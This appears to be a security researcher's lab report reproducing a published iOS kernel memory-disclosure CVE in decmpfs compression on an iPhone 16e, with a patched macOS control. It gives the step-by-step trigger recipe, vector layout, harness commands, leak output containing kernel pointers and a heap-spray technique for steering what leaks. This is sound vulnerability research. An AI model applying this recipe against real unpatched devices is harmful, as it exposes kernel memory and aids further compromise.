# CVE-2026-132412 ("Missed a Spot") — on-device check, iPhone 16e / iOS 27.0.1

**Date:** 2026-12-15
**Target:** `AiPhone` — iPhone 16e (`iPhone17,5`, `t8140`), **iOS 27.0.1 / 24A446** (pre-fix)
**Reference:** <https://willenborg.dev/blog/missed-a-spot/> (Tucker Willenborg, 2026-12-14)
**Patched-side control:** this Mac, **macOS 27.2.1 / 26B131** (post-fix)
**Harness:** `JBApp/MissedSpot.swift` → `missed` builtin in SPBYHelper (`com.sptm-lab.SPBYHelper2`), driven over the app's SSH server (`iproxy 2224 2224`)

## Verdict

**REPRODUCES on the 16e.** The published vector (2 chunks, chunk 0 decodes to 16 B, chunk 1 to
64 KiB, `uncompressed_size` = 131072) is accepted by `AppleFSCompressionTypeZlib` on 24A446 and
hands back **65 520 uninitialized bytes per decode** at `[16, 65536)` of the file, exactly as the
write-up describes. The zero-fill lands on the second chunk, not the hole:

```
[0,16)            0xAA * 16          observed  True
[16,65536)        LEAKED             observed  82.4% foreign in sample 1 (r1)
[65536,65552)     0xBB * 16          observed  True
[65552,131072)    0x00 * 65520       observed  True
```

Content **rotates between decodes** (8/8 distinct 65520-B hashes across 8 `mmap` loops;
2/2 distinct in the `read()` path). Disclosed bytes include system/app metadata
(`CFBundleIdentifier`, `DTPlatformVersion`, `DTSDKBuild`, `"Send Message"`, `UclientError`,
version string `1491.100.1`) and kernel-data-range qwords (`0xfffffff802000000`,
`0xfffffff800000065`, `0xfffffffc00000094`).

**Self-attribution arm.** With a marker spray (`missed 8 spray`: 24 files per loop, each
carrying a 64 KiB xattr value filled with a per-loop byte, then unlinked so the kernel frees
those buffers), the hole returned **403 marker bytes** across 8 loops (0x41→23, 0x43→247,
0x46→57, …). The disclosed pages are therefore memory this process caused the kernel to
allocate and free, not only ambient junk.

Controls behave exactly as the write-up predicts:
* `full` (both chunks full, `did_read == rounded_uplSize`): no hole, read-back is 100 % authored fill.
* `single` (one short chunk): `did_read = 16`, memset covers `[16, 65536)`, read-back is all zeros.

**Patched side (macOS 27.2.1):** the identical PoC is refused — `read()` returns 0 bytes / the
chunk is rejected with EINVAL, while the `full` control still decodes 65 520 bytes of authored
data. That is the same behaviour the write-up documents for 27.2.

## What was run

### 1. Published PoC, verbatim, on the Mac (patched control)

`results/cve_2026_132412_24A446_2026-12-15/poc.c` — the blog listing plus argv loop count and
`MODE=full|single` controls.

```
$ ./poc /tmp/missed/f 1        ->  "This system is patched. read() returned 0 (errno=0)."        rc=1
$ MODE=full   ./poc .../g 1    ->  65520 B of authored 0xAA/0xBB, rc=0
$ MODE=single ./poc .../h 1    ->  "This system is patched. read() returned 0 (errno=0)."        rc=1
```

`full` succeeding proves the file format and harness are valid; the leak/single variants are
rejected on 27.2.1, i.e. the fix is present on this host.

### 2. Same vector, iPhone 16e (vulnerable target)

Pushed as decmpfs vectors into the app container (`decmpfs_vectors/missed-{leak,full,single}`,
additive merge of `manifest.json`) and run through the existing `decmpfs` harness first:

```
$ decmpfs repeat 2 missed-leak missed-full missed-single
r1 missed-leak: stat=131072 read=131072B kernel-data/other?=41 other=1308 small-int=193 user-range=9 zero=14833
   KR: +0x01d8=0xffffffffffc10000 +0x1cb0=0xfffffff76c000000 +0x1d20=0xffffffffffcc0000 ...
r1 missed-full: stat=131072 read=131072B other=16384
r1 missed-single: stat=65536 read=65536B other=2 zero=8190
r2 missed-leak: ... kernel-data/other?=122 other=5623 small-int=616 user-range=17 zero=10006
```

`missed-full` = 16384 qwords of pure authored fill (no junk). `missed-single` = 16 authored bytes
+ 8190 zero qwords. Only `missed-leak` carries foreign content, and it differs run to run.

### 3. Sustained path: `mmap` + `madvise(WILLNEED)` + `msync(MS_INVALIDATE)`

New `missed` builtin (`JBApp/MissedSpot.swift`) reproduces the published recipe in-container:
empty file → `setxattr(ResourceFork)` → `setxattr(decmpfs)` → `chflags(UF_COMPRESSED)` →
`read()` gate → `mmap(MAP_SHARED)` → `madvise(MADV_WILLNEED)` (both chunks in one upl request) →
copy `[16, 65536)` → `msync(MS_INVALIDATE)` so the next loop decodes again.

```
$ missed 6
--- leak: published vector: chunk0 decodes to 16 B, chunk1 to 64 KiB
  stat size=131072 header_uncompressed_size=131072
  read() gate: got=131072B (expected 131072) -> decompression engaged [O]
    fill(0xaa)=17 zero=119125 other=11930 KERNEL_QWORDS: +0x02e8=0xffffffff000801e9 ...
  loop 1: hole=65520B fnv=f043102b65864e2f ... FOREIGN=11914
  loop 2: hole=65520B fnv=355a7474b89c7eeb ... KERNEL_QWORDS: +0x28a0=0xffffffffffa00000 ...
  loops=6 distinct_hole_hashes=6 foreign_bytes_total=99701
  VERDICT: hole content CHANGES between decodes -> recycled memory [O]
--- full: control ... loops=6 distinct_hole_hashes=1 foreign_bytes_total=0
  VERDICT: hole stayed at the authored fill/zero -> no disclosure observed [O]
--- single: control ... loops=6 distinct_hole_hashes=1 foreign_bytes_total=0
  VERDICT: hole stayed at the authored fill/zero -> no disclosure observed [O]
```

Full transcripts: `transcripts/`.

## Content of the disclosed region (host analysis)

`analyze.py` over the `read()` read-backs (2 runs) and the six 65 520-B `mmap` holes:

| artifact | size | zero | foreign | notes |
|---|---:|---:|---:|---|
| `readbacks/missed-leak_r1.bin` hole | 65 520 | 59 836 | 5 677 (8.7 %) | 38 kernel-range qwords |
| `readbacks/missed-leak_r2.bin` hole | 65 520 | 36 373 | 29 143 (44.5 %) | 118 kernel-range qwords |
| `holes/leak_hole_r1.bin` | 65 520 | 11 134 | 54 022 (82.4 %) | `Send Message`, `1491.100.1` |
| `holes/leak_hole_r2.bin` | 65 520 | 10 832 | 54 457 | escaped-JSON byte tables |
| `holes/leak_hole_r3.bin` | 65 520 | 23 982 | 41 242 | `UclientError`, `Uforbidden` |
| `holes/leak_hole_r4.bin` | 65 520 | 22 878 | 42 493 | `CFBundleIdentifier`, `DTPlatformVersion` |
| `holes/leak_hole_r5.bin` | 65 520 | 50 461 | 15 036 | 4 kernel-data pointers, `DTSDKBuild` |
| `holes/leak_hole_r6.bin` | 65 520 | 9 770 | 55 467 | 342 user-range qwords |

In `readbacks/missed-leak_r1.bin` vs `r2` the hole is only 52.3 % identical, i.e. more than half
the disclosed window is replaced on every decode.

## Interpretation, honestly bounded

* The defect and the exact layout the write-up predicts reproduce on this build. The reachable
  effect is a **kernel-memory disclosure into a file the app owns**: a uid-501 app can read
  recycled kernel memory at ~64 KiB per decode from a 16-byte header plus a 64 KiB resource
  fork, and can steer what is disclosed (marker spray) by freeing its own kernel buffers first.
* The samples above contain kernel-**data**-range qwords and system/app metadata. No aligned
  kernel-**text** pointer (`0xfffffff0_0xxxxxxx`) appeared in these 8 captures, so on this device
  a KASLR text slide was not obtained from these particular decodes. The write-up's KASLR/pointer
  claims need a pointer-dense neighbour in the recycled slot; the harness proves the slot is
  recycled (content rotates, attacker-freed buffers can be seen), not that any specific class of
  pointer is present in every decode.
* Nothing here is a write primitive: the file is read-only to the app, the values are classified
  and never dereferenced.
* Device is 27.0.1, i.e. before the 27.2 chunk-size validation. The fix could not be exercised on
  this handset; it was exercised on macOS 27.2.1 with the same PoC.

## Artifacts

```
results/cve_2026_132412_24A446_2026-12-15/
  poc.c                     published PoC (host A/B) + MODE/loop controls
  make_vector.py            builds decmpfs vectors for the on-device harness
  push_vector.py            additive push of vectors + manifest
  analyze.py                layout signature + byte/pointer/string census
  readbacks/                read() gate read-backs, 2 runs
  holes/                    6 x 65520-B mmap holes
  holes_spray/              8 x 65520-B holes from the marker-spray arm
  transcripts/              missed_6.txt, missed_spray.txt,
                            host_macos_27.2.1.txt
JBApp/MissedSpot.swift      `missed` builtin (leak / full / single / spray)
```

DBG note: `xcrun devicectl install` of the working tree failed with
`Entitlement com.apple.ane.iokit-user-access not found and could not be included in profile`.
The probe build therefore overrides `CODE_SIGN_ENTITLEMENTS` with a sandbox-only plist; the ANE
entitlement is not used by this probe and the repo file is untouched.
